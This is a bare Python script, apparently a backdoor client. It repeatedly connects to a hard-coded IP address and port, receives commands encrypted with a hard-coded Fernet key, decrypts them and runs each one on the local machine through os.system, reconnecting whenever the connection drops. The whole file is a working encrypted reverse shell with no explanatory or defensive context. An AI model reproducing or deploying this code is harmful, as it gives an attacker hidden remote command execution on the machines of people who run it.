import socket
from cryptography.fernet import Fernet, InvalidToken
import os
import time

def wait_for_available_connction(s: socket.socket, ip: str, port: int):
    while True:
        try:
            s.connect((ip, port))
            break
        except ConnectionRefusedError:
            continue


KEY = b'zfx6nDaITNGITVPuB0aVamkO7rWi-hdR4wO5FbbBM_Q='
IP = "10.100.6.209"
PORT = 8888
SOCKET = socket.socket()
fernet = Fernet(KEY)

wait_for_available_connction(SOCKET, IP, PORT)

while True:
    try:
        cmd = fernet.decrypt(SOCKET.recv(256)).decode()
        status = os.system(cmd)
    except ConnectionResetError:
        SOCKET.close()
        SOCKET = socket.socket()
        wait_for_available_connction(SOCKET, IP, PORT)
    except InvalidToken:
        SOCKET.close()
        SOCKET = socket.socket()
        wait_for_available_connction(SOCKET, IP, PORT)

